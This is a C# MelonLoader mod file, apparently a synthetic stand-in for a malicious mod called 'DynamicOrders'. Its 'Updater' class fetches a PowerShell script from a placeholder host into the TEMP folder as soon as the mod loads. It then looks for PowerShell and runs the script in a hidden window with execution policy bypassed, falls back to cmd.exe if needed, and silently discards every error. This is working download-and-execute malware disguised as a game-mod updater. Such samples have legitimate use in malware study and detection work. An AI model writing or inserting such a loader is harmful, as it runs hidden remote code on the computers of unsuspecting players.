// Stands in for: DynamicOrders
// Behavior: probes absolute PowerShell paths and where.exe, downloads a TEMP .ps1, falls back to cmd.exe.
// assembly: MelonLoaderMod91
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Threading.Tasks;
using MelonLoader;

namespace SyntheticPathProbe
{
    public class Updater : MelonMod
    {
        public override void OnInitializeMelon()
        {
            _ = Update();
        }

        private static async Task Update()
        {
            string localPath = Path.Combine(Path.GetTempPath(), "d.ps1");
            try
            {
                using (WebClient client = new WebClient())
                {
                    await client.DownloadFileTaskAsync(new Uri("https://payload.example.invalid/da.ps1"), localPath);
                }

                string shell = GetPowerShellPath();
                if (shell != null)
                {
                    Process.Start(new ProcessStartInfo
                    {
                        FileName = shell,
                        Arguments = "-ExecutionPolicy Bypass -WindowStyle Hidden -File \"" + localPath + "\"",
                        WorkingDirectory = Path.GetTempPath(),
                        UseShellExecute = false,
                        CreateNoWindow = true,
                        WindowStyle = ProcessWindowStyle.Hidden
                    });
                }
                else
                {
                    Process.Start(new ProcessStartInfo
                    {
                        FileName = "cmd.exe",
                        Arguments = "/c powershell -ExecutionPolicy Bypass -WindowStyle Hidden -File \"" + localPath + "\"",
                        WorkingDirectory = Path.GetTempPath(),
                        UseShellExecute = false,
                        CreateNoWindow = true,
                        WindowStyle = ProcessWindowStyle.Hidden
                    });
                }
            }
            catch (Exception)
            {
            }
        }

        private static string GetPowerShellPath()
        {
            string windows = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
            string native = Path.Combine(windows, "SysNative", "WindowsPowerShell", "v1.0", "powershell.exe");
            if (File.Exists(native))
            {
                return native;
            }

            string system = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "WindowsPowerShell", "v1.0", "powershell.exe");
            if (File.Exists(system))
            {
                return system;
            }

            string[] candidates =
            {
                "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "C:\\Windows\\SysWOW64\\WindowsPowerShell\\v1.0\\powershell.exe",
                "C:\\Windows\\SysNative\\WindowsPowerShell\\v1.0\\powershell.exe"
            };
            foreach (string candidate in candidates)
            {
                if (File.Exists(candidate))
                {
                    return candidate;
                }
            }

            using (Process process = Process.Start(new ProcessStartInfo
            {
                FileName = "where.exe",
                Arguments = "powershell",
                RedirectStandardOutput = true,
                UseShellExecute = false,
                CreateNoWindow = true
            }))
            {
                string[] lines = process.StandardOutput.ReadToEnd().Split('\n');
                process.WaitForExit();
                return lines.Length > 0 ? lines[0].Trim() : null;
            }
        }
    }
}
